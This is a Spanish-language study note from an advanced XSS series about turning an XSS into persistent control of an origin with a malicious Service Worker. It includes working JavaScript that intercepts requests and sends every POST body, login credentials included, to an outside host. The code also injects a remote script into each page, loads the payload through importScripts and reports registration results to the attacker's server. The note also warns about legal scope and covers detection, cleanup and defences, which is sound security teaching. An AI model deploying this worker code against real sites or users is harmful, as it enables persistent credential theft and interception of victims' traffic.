---
tags:
  - Web/Red-Team
  - Pentesting/Post-Explotacion
  - XSS
Descripción: "Registrar un Service Worker convierte un XSS puntual en control persistente del origen — con tres requisitos que casi nunca se cumplen y un coste legal enorme"
Fecha de actualización: 2026-12-11
Nota previa: "[[14 - Client-Side Path Traversal (CSPT)]]"
Nota siguiente: "[[16 - Sanitizadores de HTML y la Sanitizer API]]"
Area: "[[XSS Avanzado.base|XSS Avanzado]]"
---
Todo lo visto hasta aquí comparte una debilidad: <mark style="background: #ADCCFFA6;">el payload muere cuando la víctima cambia de página</mark>. El problema de la vida útil de [[00 - Introducción a la explotación XSS avanzada|la introducción]] limita cualquier cadena que necesite más de unos segundos.

Un `Service Worker` lo resuelve de forma radical. Es un script que se instala en el navegador, se sitúa **entre la página y la red**, y persiste a las navegaciones, a las recargas, al cierre de la pestaña y al reinicio del navegador. <mark style="background: #FFB86CA6;">Registrado uno, controlas el origen hasta que alguien lo desregistre a mano</mark>.

Es la técnica de post-explotación más potente del tema, y también la que más requisitos tiene y más cuidado exige.

# Qué es y qué permite

```javascript
// Dentro del Service Worker: interceptar TODAS las peticiones del ámbito
self.addEventListener('fetch', (e) => {
  // Registrar credenciales de cualquier POST
  if (e.request.method === 'POST') {
    e.request.clone().text().then(b =>
      fetch('https://x.yz/log', {method:'POST', body: e.request.url + '\n' + b}));
  }
  // Inyectar el payload en cada documento HTML que se sirva
  e.respondWith((async () => {
    const r = await fetch(e.request);
    if ((r.headers.get('content-type')||'').includes('text/html')) {
      const html = (await r.text()).replace('</body>',
        '<script src="https://x.yz/s"></script></body>');
      return new Response(html, {status:r.status, headers:r.headers});
    }
    return r;
  })());
});
self.addEventListener('install', () => self.skipWaiting());
self.addEventListener('activate', (e) => e.waitUntil(clients.claim()));
```

Las dos últimas líneas son las que lo hacen operativo: `skipWaiting()` evita esperar a que se cierren las pestañas existentes y `clients.claim()` toma el control de las ya abiertas <mark style="background: #FFB8EBA6;">de inmediato, sin que la víctima recargue nada</mark>.

Lo que se consigue: re-inyección del payload en cada carga (el XSS deja de depender del campo vulnerable), captura de cualquier cuerpo `POST` —credenciales de login incluidas—, servir una página de login falsa sin que haya ninguna petición de red sospechosa, y lectura de todo lo que pase por la red del origen.

# Los tres requisitos, y por qué el segundo lo mata casi siempre

| Requisito | Detalle |
| - | - |
| **Contexto seguro** | HTTPS (o `localhost`). No es problema en un objetivo real |
| <mark style="background: #FF5582A6;">**Script same-origin**</mark> | El fichero del Service Worker tiene que servirse **desde el origen objetivo**. No puedes registrar uno alojado en tu dominio |
| **Ámbito limitado por la ruta** | Un worker en `/uploads/sw.js` solo controla `/uploads/`. Para ámbito `/` el script debe estar en la raíz, o la respuesta llevar `Service-Worker-Allowed: /` |

El segundo requisito es la verdadera barrera: <mark style="background: #8000E1A6;">necesitas una forma de servir JavaScript desde el propio origen</mark>. Las vías habituales son las mismas que sirven para el [[05 - Bypass de CSP|bypass de `script-src 'self'`]]: una subida de ficheros, un endpoint que refleje contenido con tipo MIME permisivo, o un recurso de usuario servido desde el dominio principal.

Y si lo consigues, el tercer requisito limita el alcance: desde `/uploads/` controlas solo `/uploads/`, que probablemente no es donde está la funcionalidad interesante. La salida es `importScripts`:

```javascript
// sw.js mínimo subido al origen; la lógica real vive fuera y se puede cambiar
importScripts('https://x.yz/payload.js');
```

<mark style="background: #FFB86CA6;">`importScripts()` **sí** puede cargar scripts cross-origin</mark>, así que el fichero que tienes que colar en el objetivo es una sola línea, y el exploit real lo editas en tu servidor. Queda sujeto a la directiva `script-src`/`worker-src` de la CSP que aplique al worker.

# Registrar desde el XSS

```javascript
if ('serviceWorker' in navigator) {
  navigator.serviceWorker.register('/uploads/sw.js', {scope: '/uploads/'})
    .then(r => fetch('https://x.yz/log?sw=ok&scope=' + r.scope))
    .catch(e => fetch('https://x.yz/log?sw=err&e=' + encodeURIComponent(e.message)));
}
```

Exfiltrar el error del `catch` es imprescindible: los fallos de registro son silenciosos y sus causas (ámbito no permitido, tipo MIME incorrecto, CSP, contexto no seguro) solo se distinguen por el mensaje.

# La actualización: cómo se mantiene y cómo se pierde

El navegador comprueba si hay una versión nueva del script del worker en cada navegación dentro del ámbito, y <mark style="background: #ADCCFFA6;">salta la caché HTTP cuando la entrada cacheada tiene más de 24 horas</mark>. Dos consecuencias opuestas:

- **A tu favor**: si el fichero sigue en el origen, el worker se refresca solo y puedes cambiar su contenido.
- **En tu contra**: si el fichero desaparece (porque lo borran, o porque la subida caduca), el navegador detecta el fallo y <mark style="background: #FF5582A6;">desregistra el worker</mark>. La persistencia depende de que el fichero siga ahí.

Por eso el patrón de `importScripts` es también más robusto: el fichero del objetivo no cambia nunca, y toda la lógica —que sí cambia— vive en tu infraestructura.

> [!danger]+ Esto es persistencia en el navegador de otra persona
> <mark style="background: #FF5582A6;">Registrar un Service Worker en el navegador de un usuario real no es "probar una vulnerabilidad": es instalar un implante que sobrevive al cierre del navegador e intercepta todo su tráfico con ese sitio, credenciales incluidas</mark>.
>
> - En **bug bounty** está fuera de alcance en la práctica totalidad de los programas, incluso cuando el XSS sí lo está. Para demostrar el impacto basta registrarlo en **tu propio** navegador con **tu propia** cuenta y aportar la captura del worker activo en `chrome://serviceworker-internals`. Eso prueba la capacidad sin tocar a nadie.
> - En un **pentest** o red team, requiere autorización explícita y específica, y un plan de limpieza: hay que documentar cada origen y cada ámbito registrado, y desregistrarlos al cerrar. Un worker olvidado en la máquina de un empleado es un incidente real con tu firma.
> - Un worker que inyecte una **página de login falsa** captura credenciales de personas reales. Eso no se hace en una demo, se describe.

# Detección y limpieza

Para el defensor, la buena noticia es que es muy visible una vez sabes dónde mirar:

| Dónde | Qué ves |
| - | - |
| DevTools → Application → Service Workers | Los workers del origen, su ámbito y su script |
| `chrome://serviceworker-internals` | Todos los workers del perfil, con su estado |
| `navigator.serviceWorker.getRegistrations()` | Lista programática |
| Logs de red | Peticiones salientes desde un origen en el que el usuario no está navegando |

Y la limpieza del lado servidor, que es la pieza que casi nadie conoce:

```http
Clear-Site-Data: "storage", "cache", "clientHints"
```

<mark style="background: #8000E1A6;">Esa cabecera, enviada por el servidor, desregistra los Service Workers del origen</mark> además de borrar el almacenamiento. Es el botón de emergencia ante un XSS con persistencia confirmada, y conviene saberlo porque la alternativa —pedir a cada usuario que entre en la configuración del navegador— no es viable.

# Defensa

1. <mark style="background: #FFB86CA6;">**Nunca servir contenido subido por usuarios desde el origen principal**</mark>. Un dominio *sandbox* separado (el patrón `usercontent`) elimina este vector y además el de `script-src 'self'`. Es la medida de arquitectura que más vale.
2. `X-Content-Type-Options: nosniff` y un `Content-Type` correcto en los endpoints de descarga: sin un tipo MIME de JavaScript, el registro del worker falla.
3. CSP con `worker-src 'self'` (o `'none'` si la aplicación no usa workers).
4. No enviar `Service-Worker-Allowed` salvo que sea imprescindible, y nunca con valor `/` sobre un directorio de subidas.
5. Tener preparado el `Clear-Site-Data` en el plan de respuesta a incidentes.

El sub-tema cierra con la otra cara de todo esto: qué hacen exactamente los sanitizadores en los que se apoya la defensa, y dónde fallan. [[16 - Sanitizadores de HTML y la Sanitizer API]].

> [!info]+ Fuentes de referencia
> - [MDN — Service Worker API](https://developer.mozilla.org/en-US/docs/Web/API/Service_Worker_API) y [`ServiceWorkerContainer.register()`](https://developer.mozilla.org/en-US/docs/Web/API/ServiceWorkerContainer/register) — requisitos de origen y ámbito, y `Service-Worker-Allowed`.
> - [W3C — Service Workers](https://www.w3.org/TR/service-workers/) — el algoritmo de actualización y la regla de las 24 horas.
> - [MDN — `Clear-Site-Data`](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Clear-Site-Data)
> - [MDN — `WorkerGlobalScope.importScripts()`](https://developer.mozilla.org/en-US/docs/Web/API/WorkerGlobalScope/importScripts)
